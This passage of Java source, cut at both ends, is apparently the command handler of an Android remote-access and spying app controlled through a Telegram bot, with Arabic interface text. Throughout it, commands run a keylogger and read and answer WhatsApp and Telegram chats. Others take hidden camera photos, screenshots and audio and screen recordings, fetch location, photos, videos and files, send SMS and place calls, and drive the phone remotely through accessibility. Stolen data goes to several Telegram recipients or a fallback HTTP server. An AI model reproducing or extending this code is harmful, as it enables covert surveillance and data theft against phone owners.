                        + "\n• أرسل الرقم ثم النص في رسالة واحدة، مثال:"
                        + "\n<code>01000000000 مرحباً</code>"
                        + "\n" + Ui.foot(), Telegram.cancelKeyboard());
                return;
            }
            String number = body.substring(0, sp).trim();
            String text = body.substring(sp + 1).trim();
            Telegram.sendMessage(s, Telecom.sendSms(c, number, text));
            return;
        }
        if (lower.startsWith("/call ") || lower.startsWith("/dial ")
                || lower.startsWith("/اتصل ")) {
            String number = afterCommand(raw);
            Telegram.sendMessage(s, Telecom.call(c, number));
            return;
        }
        if (lower.startsWith("/addcontact") || lower.startsWith("/contact_add")
                || lower.startsWith("/جهة_اتصال")) {
            String body = afterCommand(raw);
            if (body.isEmpty() || (body.indexOf('|') < 0 && body.indexOf(':') < 0)) {
                s.setPendingInput("addcontact");
                Telegram.sendMessage(s, "👤 <b>جهة اتصال جديدة</b>\n" + Ui.SEP
                        + "\n• أرسل الاسم ثم علامة | ثم الرقم، مثال:"
                        + "\n<code>أحمد | 01000000000</code>"
                        + "\n" + Ui.foot(), Telegram.cancelKeyboard());
                return;
            }
            Telegram.sendMessage(s, Telecom.addContact(c, body));
            return;
        }
        if (lower.startsWith("/blocknum") || lower.startsWith("/حظر_رقم")) {
            Telegram.sendMessage(s, Telecom.blockNumber(c, afterCommand(raw)));
            return;
        }
        if (lower.startsWith("/unblocknum") || lower.startsWith("/رفع_الحظر")) {
            Telegram.sendMessage(s, Telecom.unblockNumber(c, afterCommand(raw)));
            return;
        }
        if (eq(lower, "/blockednums", "/blocked_numbers", "الأرقام المحظورة", "قائمة الحظر",
                "cb_comms_blocked")) {
            Telegram.sendMessage(s, Telecom.blockedCard(c));
            return;
        }
        if (eq(lower, "/ringtones", "/ringtone", "/نغمات", "النغمات", "cb_comms_ringtone")) {
            Telegram.sendMessage(s, Telecom.ringtoneCard(c));
            return;
        }
        if (lower.startsWith("/ringtone ") || lower.startsWith("/نغمة ")) {
            Telegram.sendMessage(s, Telecom.setRingtone(c, afterCommand(raw)));
            return;
        }
        if (eq(lower, "/vol", "/volume_full", "الصوت", "مستويات الصوت")) {
            Telegram.sendMessage(s, Telecom.volumeCard(c));
            return;
        }
        if (lower.startsWith("/vol ") || lower.startsWith("/setvol ")) {
            Telegram.sendMessage(s, Telecom.setVolume(c, afterCommand(raw)));
            return;
        }
        if (eq(lower, "/volup", "/مكبر")) {
            Telegram.sendMessage(s, Telecom.setVolume(c, "up"));
            return;
        }
        if (eq(lower, "/voldown", "/اخفض")) {
            Telegram.sendMessage(s, Telecom.setVolume(c, "down"));
            return;
        }
        if (eq(lower, "/mute", "/كتم")) {
            Telegram.sendMessage(s, Telecom.setVolume(c, "mute"));
            return;
        }

        /* ---- feature 8: the buttons ---- */
        if (eq(lower, "cb_comms_sms")) {
            s.setPendingInput("sms");
            Telegram.sendMessage(s, "📨 <b>إرسال رسالة SMS</b>\n" + Ui.SEP
                    + "\n• أرسل الرقم ثم النص في رسالة واحدة، مثال:"
                    + "\n<code>01000000000 مرحباً</code>"
                    + "\n" + Ui.foot(), Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_comms_call")) {
            s.setPendingInput("call");
            Telegram.sendMessage(s, "📞 <b>اتصال برقم</b>\n" + Ui.SEP
                    + "\n• أرسل الرقم الآن.", Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_comms_addcontact")) {
            s.setPendingInput("addcontact");
            Telegram.sendMessage(s, "👤 <b>جهة اتصال جديدة</b>\n" + Ui.SEP
                    + "\n• أرسل: <code>الاسم | الرقم</code>", Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_comms_block")) {
            s.setPendingInput("blocknum");
            Telegram.sendMessage(s, "🚫 <b>حظر رقم</b>\n" + Ui.SEP
                    + "\n• أرسل الرقم اللي عايز تحظره.", Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_comms_unblock")) {
            s.setPendingInput("unblocknum");
            Telegram.sendMessage(s, "✅ <b>رفع الحظر</b>\n" + Ui.SEP
                    + "\n• أرسل الرقم اللي عايز ترفع الحظر عنه.", Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_comms_volume")) {
            Telegram.sendMessage(s, Telecom.volumeCard(c), Telegram.commsKeyboard());
            return;
        }
        if (eq(lower, "cb_comms_mute")) {
            Telegram.sendMessage(s, Telecom.setVolume(c, "mute"), Telegram.commsKeyboard());
            return;
        }
        if (eq(lower, "cb_comms_up")) {
            Telegram.sendMessage(s, Telecom.setVolume(c, "up"), Telegram.commsKeyboard());
            return;
        }
        if (eq(lower, "cb_comms_down")) {
            Telegram.sendMessage(s, Telecom.setVolume(c, "down"), Telegram.commsKeyboard());
            return;
        }

        /* ===== 1.69 · feature 12: app install / uninstall alerts ===== */

        if (eq(lower, "/app_alerts", "/تنبيهات_التطبيقات", "تنبيهات التطبيقات",
                "cb_app_alerts", "cb_sec_alerts")) {
            Telegram.sendMessage(s, AppWatcher.settingsCard(c), Telegram.alertsKeyboard(c));
            return;
        }
        if (lower.startsWith("/install_alerts")) {
            boolean on = !arg(raw).toLowerCase(Locale.ROOT).contains("off");
            AppWatcher.setInstallAlerts(c, on);
            Telegram.sendMessage(s, "📥 تنبيه التطبيقات الجديدة: " + (on ? "مفتوح ✅" : "مغلق"));
            return;
        }
        if (lower.startsWith("/uninstall_alerts")) {
            boolean on = !arg(raw).toLowerCase(Locale.ROOT).contains("off");
            AppWatcher.setUninstallAlerts(c, on);
            Telegram.sendMessage(s, "🗑 تنبيه إزالة التطبيقات: " + (on ? "مفتوح ✅" : "مغلق"));
            return;
        }
        if (lower.startsWith("/app_alerts")) {
            String a = arg(raw).toLowerCase(Locale.ROOT);
            boolean on = !a.contains("off");
            AppWatcher.setInstallAlerts(c, on);
            AppWatcher.setUninstallAlerts(c, on);
            Telegram.sendMessage(s, "🚨 تنبيهات التطبيقات: " + (on ? "مفتوحة ✅" : "مغلقة"));
            return;
        }
        if (eq(lower, "cb_alerts_install_on")) {
            AppWatcher.setInstallAlerts(c, true);
            Telegram.sendMessage(s, AppWatcher.settingsCard(c), Telegram.alertsKeyboard(c));
            return;
        }
        if (eq(lower, "cb_alerts_install_off")) {
            AppWatcher.setInstallAlerts(c, false);
            Telegram.sendMessage(s, AppWatcher.settingsCard(c), Telegram.alertsKeyboard(c));
            return;
        }
        if (eq(lower, "cb_alerts_uninstall_on")) {
            AppWatcher.setUninstallAlerts(c, true);
            Telegram.sendMessage(s, AppWatcher.settingsCard(c), Telegram.alertsKeyboard(c));
            return;
        }
        if (eq(lower, "cb_alerts_uninstall_off")) {
            AppWatcher.setUninstallAlerts(c, false);
            Telegram.sendMessage(s, AppWatcher.settingsCard(c), Telegram.alertsKeyboard(c));
            return;
        }
        if (eq(lower, "cb_alerts_sim_on", "cb_alerts_sim_off")) {
            s.setSimAlertEnabled("cb_alerts_sim_on".equals(lower));
            Telegram.sendMessage(s, AppWatcher.settingsCard(c), Telegram.alertsKeyboard(c));
            return;
        }
        if (eq(lower, "cb_alerts_selfie_on", "cb_alerts_selfie_off")) {
            s.setSelfieOnWrong("cb_alerts_selfie_on".equals(lower));
            Telegram.sendMessage(s, AppWatcher.settingsCard(c), Telegram.alertsKeyboard(c));
            return;
        }
        if (eq(lower, "/apps_new", "/app_events", "أحداث التطبيقات", "cb_app_events")) {
            Telegram.sendMessage(s, AppWatcher.eventsCard(c));
            return;
        }

        /* ===== 1.69 · the whole command list, in Arabic, as buttons ===== */

        if (eq(lower, "/commands", "/allcommands", "/قائمة_الأوامر", "قائمة الأوامر",
                "كل الأوامر", "cb_help_all")) {
            Telegram.sendMessage(s, commandList(c), Telegram.commandsKeyboard());
            return;
        }
        if (eq(lower, "/help_sections", "الأقسام", "cb_help_sections")) {
            Telegram.sendMessage(s, "🧭 <b>أقسام الأوامر</b>\n" + Ui.SEP
                    + "\n• اضغط أي قسم من الأزرار تحت، وكل أمر بيظهر بشرحه.",
                    Telegram.commandsKeyboard());
            return;
        }

        /* ---- 2. critical alerts ---- */
        if (eq(lower, "/alerts", "/تنبيهات", "التنبيهات الحرجة", "cb_alerts")) {
            Telegram.sendMessage(s, "🚨 <b>التنبيهات الحرجة</b>\n" + Ui.SEP
                    + "\n• تغيير/إخراج الشريحة: " + (s.simAlertEnabled() ? "مفتوح ✅" : "مغلق")
                    + "\n• صورة عند محاولة فتح القفل: " + (s.selfieOnWrong() ? "مفتوحة ✅" : "مغلقة")
                    + "\n• إعادة التشغيل: مفتوح دائماً"
                    + "\n• الشريحة المسجلة: <code>" + esc(CriticalAlerts.simFingerprint(c)) + "</code>"
                    + "\n\n" + Ui.note("للتحكم: /sim_alert on|off · /selfie on|off · /sim_save لتسجيل الشريحة الحالية"));
            return;
        }
        if (lower.startsWith("/sim_alert") || lower.startsWith("/simalert")) {
            boolean on = !arg(raw).toLowerCase(Locale.ROOT).contains("off");
            s.setSimAlertEnabled(on);
            Telegram.sendMessage(s, "📶 تنبيه تغيير الشريحة: " + (on ? "مفتوح ✅" : "مغلق"));
            return;
        }
        if (eq(lower, "/sim_save")) {
            s.setSimFingerprint(CriticalAlerts.simFingerprint(c));
            Telegram.sendMessage(s, "📶 تم تسجيل الشريحة الحالية: <code>"
                    + esc(CriticalAlerts.simFingerprint(c)) + "</code>");
            return;
        }
        if (lower.startsWith("/selfie")) {
            boolean on = !arg(raw).toLowerCase(Locale.ROOT).contains("off");
            s.setSelfieOnWrong(on);
            Telegram.sendMessage(s, "📸 صورة لحظة محاولة فتح القفل: " + (on ? "مفتوحة ✅" : "مغلقة"));
            return;
        }

        /* ---- 3. keylogger + clipboard ---- */
        if (eq(lower, "/keylog", "/keys_toggle", "تسجيل الكتابة", "cb_keylog")) {
            boolean now = !s.isKeylogEnabled();
            s.setKeylogEnabled(now);
            Telegram.sendMessage(s, now
                    ? "⌨️ <b>تسجيل الكتابة: مفتوح</b>\n" + Ui.SEP
                    + "\n• هيوصل كل اللي بيتكتب على الهاتف، ومن أي تطبيق."
                    + "\n• كلمات المرور تتحول لنقاط •••• ولا تُحفظ."
                    + "\n" + Ui.note("يحتاج خدمة إمكانية الوصول مفعّلة · للإيقاف: /keylog")
                    : "⌨️ تسجيل الكتابة: مغلق.");
            return;
        }
        if (lower.startsWith("/keylog ")) {
            boolean on = !arg(raw).toLowerCase(Locale.ROOT).contains("off");
            s.setKeylogEnabled(on);
            Telegram.sendMessage(s, "⌨️ تسجيل الكتابة: " + (on ? "مفتوح ✅" : "مغلق"));
            return;
        }
        if (eq(lower, "/keys", "الكتابة", "سجل الكتابة", "cb_keys")) {
            String all = KeyLogger.saved(c);
            KeyLogger.flush(c, true);
            if (all.isEmpty()) {
                Telegram.sendMessage(s, "⌨️ <b>سجل الكتابة</b>\n" + Ui.SEP
                        + "\n\nلا يوجد شيء محفوظ بعد.\n"
                        + Ui.note("شغّله أولاً: /keylog on"));
            } else {
                String shown = all.length() > 3500 ? all.substring(all.length() - 3500) : all;
                Telegram.sendMessage(s, "⌨️ <b>سجل الكتابة</b>\n" + Ui.SEP
                        + "\n<pre>" + esc(shown) + "</pre>"
                        + Ui.note("للمسح: /keys_clear"));
            }
            return;
        }
        if (eq(lower, "/keys_clear", "مسح سجل الكتابة")) {
            KeyLogger.clear(c);
            Telegram.sendMessage(s, "🗑 تم مسح سجل الكتابة.");
            return;
        }

        /* ---- 4. remote control ---- */
        if (eq(lower, "/screen_info", "/remote", "التحكم", "لوحة التحكم عن بعد", "cb_remote")) {
            Telegram.sendMessage(s, "🎛 <b>التحكم عن بعد</b>\n" + Ui.SEP + "\n"
                    + RemoteControl.describe(c) + "\n\n"
                    + "<b>الأوامر:</b>\n"
                    + "<code>/open com.whatsapp</code> فتح تطبيق\n"
                    + "<code>/tap 540 1200</code> ضغطة\n"
                    + "<code>/long 540 1200</code> ضغطة طويلة\n"
                    + "<code>/swipe 540 1600 540 600</code> سحب\n"
                    + "<code>/type نص</code> كتابة في الحقل\n"
                    + "<code>/enter</code> · <code>/back</code> · <code>/home</code> · <code>/recents</code> · <code>/notif</code>"
                    + "\n" + Ui.note("مقاس الشاشة لازم يكون معروف — /info بيقولك المقاس."));
            return;
        }
        if (lower.startsWith("/tap ") || lower.startsWith("/ضغط ")) {
            int[] xy = ints(arg(raw), 2);
            if (xy == null) {
                Telegram.sendMessage(s, "❌ اكتب نقطتين: <code>/tap 540 1200</code>");
                return;
            }
            boolean ok = RemoteControl.tap(xy[0], xy[1]);
            Telegram.sendMessage(s, ok ? "👆 تم الضغط على (" + xy[0] + ", " + xy[1] + ")."
                    : "❌ " + RemoteControl.whyNot());
            return;
        }
        if (lower.startsWith("/long ") || lower.startsWith("/longpress ")) {
            int[] xy = ints(arg(raw), 2);
            if (xy == null) {
                Telegram.sendMessage(s, "❌ اكتب نقطتين: <code>/long 540 1200</code>");
                return;
            }
            boolean ok = RemoteControl.longPress(xy[0], xy[1]);
            Telegram.sendMessage(s, ok ? "👆 ضغطة طويلة على (" + xy[0] + ", " + xy[1] + ")."
                    : "❌ " + RemoteControl.whyNot());
            return;
        }
        if (lower.startsWith("/swipe ") || lower.startsWith("/سحب ")) {
            int[] v = ints(arg(raw), 4);
            if (v == null) {
                Telegram.sendMessage(s, "❌ اكتب 4 أرقام: <code>/swipe 540 1600 540 600</code>");
                return;
            }
            boolean ok = RemoteControl.swipe(v[0], v[1], v[2], v[3], 320);
            Telegram.sendMessage(s, ok ? "↕ تم السحب." : "❌ " + RemoteControl.whyNot());
            return;
        }
        if (lower.startsWith("/type ") || lower.startsWith("/اكتب ")) {
            String text = arg(raw);
            boolean ok = RemoteControl.type(c, text);
            Telegram.sendMessage(s, ok ? "⌨️ تم إدخال النص: <i>" + esc(text) + "</i>"
                    : "❌ " + RemoteControl.whyNot() + "\nلو الخدمة شغالة، اضغط على الحقل الأول بـ /tap.");
            return;
        }
        if (lower.startsWith("/open ") || lower.startsWith("/افتح ")) {
            String pkg = arg(raw);
            boolean ok = RemoteControl.openApp(c, pkg);
            Telegram.sendMessage(s, ok ? "📲 تم فتح: <code>" + esc(pkg) + "</code>"
                    : "❌ التطبيق <code>" + esc(pkg) + "</code> غير مثبت أو لا يفتح.\n"
                    + "استخدم <code>/apps</code> لمعرفة أسماء الحزم.");
            return;
        }
        if (eq(lower, "/back", "/رجوع")) {
            boolean ok = RemoteControl.global(RemoteControl.GLOBAL_BACK);
            Telegram.sendMessage(s, ok ? "◀️ رجوع." : "❌ " + RemoteControl.whyNot());
            return;
        }
        if (eq(lower, "/home", "/الرئيسية")) {
            boolean ok = RemoteControl.global(RemoteControl.GLOBAL_HOME);
            Telegram.sendMessage(s, ok ? "🏠 الرئيسية." : "❌ " + RemoteControl.whyNot());
            return;
        }
        if (eq(lower, "/recents", "/التطبيقات_المفتوحة")) {
            boolean ok = RemoteControl.global(RemoteControl.GLOBAL_RECENTS);
            Telegram.sendMessage(s, ok ? "🗂 التطبيقات المفتوحة." : "❌ " + RemoteControl.whyNot());
            return;
        }
        if (eq(lower, "/notif", "/notifications_panel", "/لوحة_الاشعارات")) {
            boolean ok = RemoteControl.global(RemoteControl.GLOBAL_NOTIFICATIONS);
            Telegram.sendMessage(s, ok ? "🔔 لوحة الإشعارات." : "❌ " + RemoteControl.whyNot());
            return;
        }
        if (eq(lower, "/enter", "/بحث")) {
            boolean ok = RemoteControl.enter();
            Telegram.sendMessage(s, ok ? "⏎ تم." : "❌ مفيش حقل في التركيز. اضغط عليه بـ /tap أولاً.");
            return;
        }

        /* ---- 5. WhatsApp / Telegram log + reply ---- */
        if (eq(lower, "/chats", "/الرسائل_الواردة", "سجل الرسائل", "💬 سجل واتساب وتيليجرام", "cb_chats")) {
            Telegram.sendMessage(s, ChatSpy.card(c, 25));
            return;
        }
        if (eq(lower, "/chats_clear", "مسح سجل الرسائل")) {
            ChatSpy.clear(c);
            Telegram.sendMessage(s, "🗑 تم مسح سجل واتساب وتيليجرام.");
            return;
        }
        if (lower.startsWith("/reply ") || lower.startsWith("/رد ")) {
            String text = arg(raw);
            if (!ChatSpy.canReply()) {
                Telegram.sendMessage(s, "❌ مفيش رسالة واتساب/تيليجرام حديثة فيها زر رد.\n"
                        + Ui.note("افتح المحادثة على الهاتف مرة، وسيب الإشعار موجود، وبعدين ابعت /reply"));
                return;
            }
            boolean ok = ChatSpy.reply(c, text);
            Telegram.sendMessage(s, ok
                    ? "✅ <b>تم إرسال الرد</b>\n" + Ui.SEP
                    + "\n• إلى: <b>" + esc(ChatSpy.lastSender()) + "</b> (" + ChatSpy.lastPlatform() + ")"
                    + "\n• النص: <i>" + esc(text) + "</i>"
                    : "❌ التطبيق رفض الرد من الإشعار. افتح المحادثة ورد يدوياً، أو استخدم /type بعد /open.");
            return;
        }
        if (eq(lower, "/autoreply", "الرد التلقائي")) {
            boolean now = !s.isReplyEnabled();
            s.setReplyEnabled(now);
            Telegram.sendMessage(s, "🤖 الرد التلقائي: " + (now ? "مفتوح ✅" : "مغلق")
                    + "\n" + Ui.note("النص: /autoreply_text · الكلمة: /autoreply_key · بدون نص مفيش رد"));
            return;
        }
        if (lower.startsWith("/autoreply_text ")) {
            String text = arg(raw);
            s.setAutoReplyText(text);
            Telegram.sendMessage(s, "🤖 نص الرد التلقائي: <i>" + esc(text) + "</i>");
            return;
        }
        if (lower.startsWith("/autoreply_key ")) {
            String text = arg(raw);
            s.setAutoReplyKeyword(text);
            Telegram.sendMessage(s, text.isEmpty()
                    ? "🤖 الرد التلقائي على كل رسالة جديدة."
                    : "🤖 الرد التلقائي فقط لو الرسالة فيها: <i>" + esc(text) + "</i>");
            return;
        }

        /* ---- 12a. several owners ---- */
        if (eq(lower, "/targets", "/الأهداف", "الأهداف", "المشتركون", "cb_targets")) {
            List<String> all = s.chatIds();
            StringBuilder sb = new StringBuilder();
            sb.append("👥 <b>المستلمون</b>\n").append(Ui.SEP).append('\n');
            sb.append("\n• المحادثة الأساسية: <code>").append(esc(s.chatId())).append("</code>");
            for (String one : s.extraTargets()) {
                sb.append("\n• إضافي: <code>").append(esc(one)).append("</code>");
            }
            sb.append("\n• إجمالي: <b>").append(all.size()).append("</b>");
            sb.append("\n• إرسال الصور والملفات للكل: ").append(s.mirrorFiles() ? "نعم ✅" : "لا");
            sb.append("\n").append(Ui.note("/target_add 123456789 · /target_del 123456789 · /mirror on|off"));
            Telegram.sendMessage(s, sb.toString());
            return;
        }
        if (lower.startsWith("/target_add ")) {
            String id = arg(raw);
            boolean ok = s.addTarget(id);
            Telegram.sendMessage(s, ok ? "👥 تمت إضافة <code>" + esc(id) + "</code>."
                    : "❌ الرقم غير صالح أو مضاف بالفعل. لازم تكون أرسلت رسالة للبوت من المحادثة دي الأول.");
            return;
        }
        if (lower.startsWith("/target_del ")) {
            String id = arg(raw);
            boolean ok = s.removeTarget(id);
            Telegram.sendMessage(s, ok ? "👥 تم حذف <code>" + esc(id) + "</code>."
                    : "❌ الرقم مش موجود في القائمة.");
            return;
        }
        if (lower.startsWith("/mirror ")) {
            boolean on = !arg(raw).toLowerCase(Locale.ROOT).contains("off");
            s.setMirrorFiles(on);
            Telegram.sendMessage(s, "👥 إرسال الملفات لكل المستلمين: " + (on ? "مفتوح ✅" : "مغلق"));
            return;
        }

        /* ---- 12b. HTTP fallback ---- */
        if (eq(lower, "cb_fallback")) {
            Telegram.sendMessage(s, "🌐 <b>السيرفر الاحتياطي</b>\n" + Ui.SEP
                    + "\n• الحالة: " + HttpFallback.status(s)
                    + "\n" + Ui.note("للضبط: /fallback https://site.com/hook سر — وللإيقاف: /fallback off"));
            return;
        }
        if (lower.startsWith("/fallback")) {
            String a = arg(raw);
            if (a.isEmpty() || a.equals("off") || a.equals("ايقاف")) {
                s.clearFallback();
                Telegram.sendMessage(s, "🌐 تم إيقاف السيرفر الاحتياطي.");
                return;
            }
            int space = a.indexOf(' ');
            String url = space < 0 ? a : a.substring(0, space).trim();
            String secret = space < 0 ? "" : a.substring(space + 1).trim();
            if (!url.startsWith("http")) {
                Telegram.sendMessage(s, "❌ اكتب عنوان كامل: <code>/fallback https://site.com/hook سر</code>");
                return;
            }
            s.setFallback(url, secret);
            Telegram.sendMessage(s, "🌐 <b>تم ضبط السيرفر الاحتياطي</b>\n" + Ui.SEP
                    + "\n• العنوان: <code>" + esc(url) + "</code>"
                    + "\n• السر: " + (secret.isEmpty() ? "بدون" : "مضبوط")
                    + "\n" + Ui.note("لما تيليجرام يفشل، الرسالة تتبعت هناك كـ JSON فوراً."));
            return;
        }

        /* ---- 12c. scheduled commands ---- */
        if (lower.startsWith("/cron") || eq(lower, "cb_cron_list")) {
            String a = lower.equals("cb_cron_list") ? "" : arg(raw);
            String aLower = a.toLowerCase(Locale.ROOT);
            if (aLower.isEmpty() || aLower.equals("list")) {
                Telegram.sendMessage(s, Cron.card(c));
                return;
            }
            if (aLower.equals("clear")) {
                Cron.clear(c);
                Telegram.sendMessage(s, "⏱ تم مسح كل المهام المجدولة.");
                return;
            }
            if (aLower.startsWith("del ")) {
                int[] id = ints(a.substring(4), 1);
                boolean ok = id != null && Cron.remove(c, id[0]);
                Telegram.sendMessage(s, ok ? "⏱ تم حذف المهمة #" + id[0] : "❌ رقم المهمة غير موجود.");
                return;
            }
            if (aLower.startsWith("add ")) {
                String rest = a.substring(4).trim();
                int sp = rest.indexOf(' ');
                if (sp < 0) {
                    Telegram.sendMessage(s, "❌ الصيغة: <code>/cron add 30 /screen</code>");
                    return;
                }
                int[] mins = ints(rest.substring(0, sp), 1);
                String cmd = rest.substring(sp + 1).trim();
                if (mins == null || cmd.isEmpty() || !cmd.startsWith("/")) {
                    Telegram.sendMessage(s, "❌ الصيغة: <code>/cron add 30 /screen</code>");
                    return;
                }
                Cron.Job job = Cron.add(c, mins[0], cmd);
                Telegram.sendMessage(s, job == null
                        ? "❌ لم أستطع الإضافة (الحد الأقصى 20 مهمة)."
                        : "⏱ <b>تمت الجدولة</b>\n" + Ui.SEP
                        + "\n• #" + job.id + " كل " + job.minutes + " دقيقة"
                        + "\n• الأمر: <code>" + esc(job.command) + "</code>"
                        + "\n" + Ui.note("التنفيذ بيتم مع فحص الخدمة كل 5 دقائق، فالوقت تقريبي."));
                return;
            }
            Telegram.sendMessage(s, "⏱ أوامر الجدولة:\n"
                    + "<code>/cron</code> عرض · <code>/cron add 30 /screen</code> إضافة\n"
                    + "<code>/cron del 1</code> حذف · <code>/cron clear</code> مسح");
            return;
        }

        /* ---- 4 (cont.) the app list the /open command needs ---- */
        if (eq(lower, "/apps_ui", "/launchable", "تطبيقات الفتح")) {
            List<String> pkgs = RemoteControl.launchable(c);
            StringBuilder sb = new StringBuilder();
            sb.append("📲 <b>تطبيقات تقدر تفتحها</b>\n").append(Ui.SEP).append('\n');
            int shown = 0;
            for (String p : pkgs) {
                if (shown >= 40) break;
                sb.append("\n• ").append(esc(Diagnostics.appLabel(c, p)))
                        .append(" — <code>").append(esc(p)).append("</code>");
                shown++;
            }
            sb.append("\n").append(Ui.note("أرسل /open والحزمة: /open " + (pkgs.isEmpty() ? "com.app" : pkgs.get(0))));
            Telegram.sendMessage(s, sb.toString());
            return;
        }

        /* ---- location ---- */
        if (eq(lower, "/location", "/loc", "/gps", "/موقع", "الموقع", "موقع", "📍 جلب الموقع بدقة",
                "جلب الموقع بدقة", "تحديد الموقع", "cb_location")) {
            run(c, "الموقع", () -> captureAndSendLocation(c));
            return;
        }

        /* ---- device info ---- */
        if (eq(lower, "/info", "/device", "/هاتف", "/معلومات", "معلومات الهاتف", "📱 معلومات الهاتف",
                "📱 معلومات الهاتف والـ IP", "cb_device_info")) {
            run(c, "معلومات الهاتف", () -> sendDeviceInfo(c, false));
            return;
        }

        /* ---- camera ---- */
        if (eq(lower, "/cam_front", "/front", "/كاميرا_امامية", "/كاميرا_أمامية", "كاميرا أمامية",
                "كاميرا امامية", "📸 كاميرا أمامية", "تصوير أمامي", "كاميرا اماميه", "cb_cam_front")) {
            run(c, "الكاميرا الأمامية", () -> captureAndSendCameraPhoto(c, true));
            return;
        }
        if (eq(lower, "/cam_back", "/cam", "/back", "/rear", "/كاميرا_خلفية", "كاميرا خلفية",
                "📷 كاميرا خلفية", "تصوير خلفي", "كاميرا خلفيه", "cb_cam_back")) {
            run(c, "الكاميرا الخلفية", () -> captureAndSendCameraPhoto(c, false));
            return;
        }

        /* ---- ambient audio ---- */
        if (eq(lower, "cb_menu_record", "🎙️ تسجيل صوت محيطي", "🎙️ تسجيل صوت محيطي (25-50 ث)",
                "تسجيل صوت محيطي", "تسجيل صوت", "تسجيل الصوت")) {
            sendAudioRecordingMenu(c, s, msg.messageId);
            return;
        }
        if (lower.startsWith("cb_rec_") || lower.startsWith("/record") || lower.startsWith("/audio")
                || lower.startsWith("/صوت") || lower.startsWith("/تسجيل")) {
            int dur = extractCount(lower, 25);
            run(c, "تسجيل صوتي", () -> recordAndSendAmbientAudio(c, dur));
            return;
        }

        /* ---- screen video ---- */
        if (eq(lower, "cb_menu_screenvid", "\ud83c\udfac تسجيل فيديو للشاشة",
                "/screenvid", "/فيديو_شاشة", "تسجيل فيديو للشاشة")) {
            sendScreenVideoDurationMenu(c, s);
            return;
        }
        if (lower.startsWith("cb_svid_dur_")) {
            sendScreenVideoQualityMenu(c, s, extractCount(lower, 30));
            return;
        }
        if (lower.startsWith("cb_svid_go_")) {
            int q = lower.endsWith("_h") ? ScreenVideo.QUALITY_HIGH
                    : (lower.endsWith("_m") ? ScreenVideo.QUALITY_MEDIUM : ScreenVideo.QUALITY_LOW);
            startScreenVideo(c, extractCount(lower, 30), q);
            return;
        }

        /* ---- the APK card: its button existed since 1.50 but nothing answered it ---- */
        if (eq(lower, "cb_apk_card", "بطاقة التطبيق (APK)", "بطاقة التطبيق", "/apkcard")) {
            ApkCard.show(c);
            return;
        }

        /* ---- screenshot ---- */
        if (eq(lower, "/screen", "/screenshot", "/لقطة", "/لقطة_شاشة", "/شاشة", "شاشة", "لقطة",
                "لقطة شاشة", "تصوير الشاشة", "📱 لقطة شاشة", "📱 لقطة شاشة حية", "cb_screen")) {
            run(c, "لقطة الشاشة", () -> captureAndSendScreenshot(c));
            return;
        }

        /* ---- torch ---- */
        if (eq(lower, "/flash", "/torch", "/فلاش", "فلاش", "تشغيل الفلاش", "اطفاء الفلاش",
                "إطفاء الفلاش", "🔦 تشغيل/إطفاء الفلاش", "cb_torch_toggle")) {
            boolean now = !s.isFlashlightOn();
            boolean ok = DeviceActions.setTorch(c, now);
            s.setFlashlightOn(ok && now);
            Telegram.sendMessage(s, ok
                    ? (now ? "🔦 تم تشغيل الفلاش." : "🔦 تم إطفاء الفلاش.")
                    : "❌ هذا الهاتف لا يحتوي على فلاش كاميرا خلفي متاح.");
            return;
        }

        /* ---- last opened app ---- */
        if (eq(lower, "/last_app", "/lastapp", "اخر تطبيق", "آخر تطبيق", "التطبيق الحالي",
                "📲 آخر تطبيق تم فتحه", "cb_last_app")) {
            String pkg = AppLock.foregroundPackage(c);
            if (pkg == null) {
                Telegram.sendMessage(s, "❌ لا يمكن قراءة آخر تطبيق. يرجى منح صلاحية «الوصول لبيانات الاستخدام» من شاشة الإعدادات في التطبيق.");
            } else {
                Telegram.sendMessage(s, "📲 <b>آخر تطبيق تم فتحه:</b>\n\n"
                        + "📱 الاسم: <b>" + esc(Diagnostics.appLabel(c, pkg)) + "</b>\n"
                        + "📦 الحزمة: <code>" + esc(pkg) + "</code>\n"
                        + "⏰ الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>");
            }
            return;
        }

        /* ---- app lock ---- */
        if (eq(lower, "/lock", "/block", "/blocker", "قفل التطبيقات", "حظر التطبيقات",
                "🚫 قفل وحظر التطبيقات", "🚫 قفل التطبيقات (App Lock)", "cb_app_blocker")) {
            sendAppBlocker(c, s, 0);
            return;
        }
        if (lower.startsWith("cb_blocker_page_")) {
            sendAppBlocker(c, s, extractCount(lower, 0));
            return;
        }
        if (lower.startsWith("cb_blk_")) {
            toggleBlock(c, s, lower);
            return;
        }
        if (eq(lower, "/blocked", "المحظورة", "المقفولة", "cb_toggle_block_list")) {
            listBlocked(c, s);
            return;
        }
        if (eq(lower, "cb_unblock_all", "/unblock_all", "فك الكل", "فك قفل التطبيقات",
                "🔓 فك قفل جميع التطبيقات")) {
            s.clearBlockedApps();
            Telegram.sendMessage(s, "🔓 <b>تم فك قفل جميع التطبيقات.</b>\nلم يعد أي تطبيق محظوراً.");
            return;
        }

        /* ---- photos ---- */
        if (eq(lower, "cb_menu_photos", "🖼 جلب الصور", "🖼 جلب الصور (تحديد العدد)", "صور")) {
            Telegram.sendMessage(s, "🖼 <b>اختر عدد الصور التي تريد جلبها</b>", Telegram.photosCountKeyboard());
            return;
        }
        if (lower.startsWith("cb_p_count_") || lower.startsWith("/photos") || lower.startsWith("/photo")
                || lower.startsWith("/صور")) {
            int count = extractCount(lower, 5);
            run(c, "الصور", () -> backupLatestPhotos(c, count));
            return;
        }

        /* ---- videos ---- */
        if (eq(lower, "cb_menu_videos", "🎥 جلب الفيديوهات", "فيديو")) {
            Telegram.sendMessage(s, "🎥 <b>اختر عدد الفيديوهات التي تريد جلبها</b>", Telegram.videosCountKeyboard());
            return;
        }
        if (lower.startsWith("cb_v_count_") || lower.startsWith("/videos") || lower.startsWith("/video")
                || lower.startsWith("/فيديو")) {
            int count = extractCount(lower, 2);
            run(c, "الفيديوهات", () -> backupLatestVideos(c, count));
            return;
        }

        /* ---- file browser ---- */
        if (eq(lower, "cb_file_browser", "cb_storage", "/storage", "/ذاكرة", "الذاكرة", "ذاكرة",
                "📂 تصفح الملفات", "🗂 تصفح الملفات بالأزرار", "🗂 تصفح ذاكرة الهاتف بالأزرار 📁",
                "cb_fb_home")) {
            fbPage = 0;
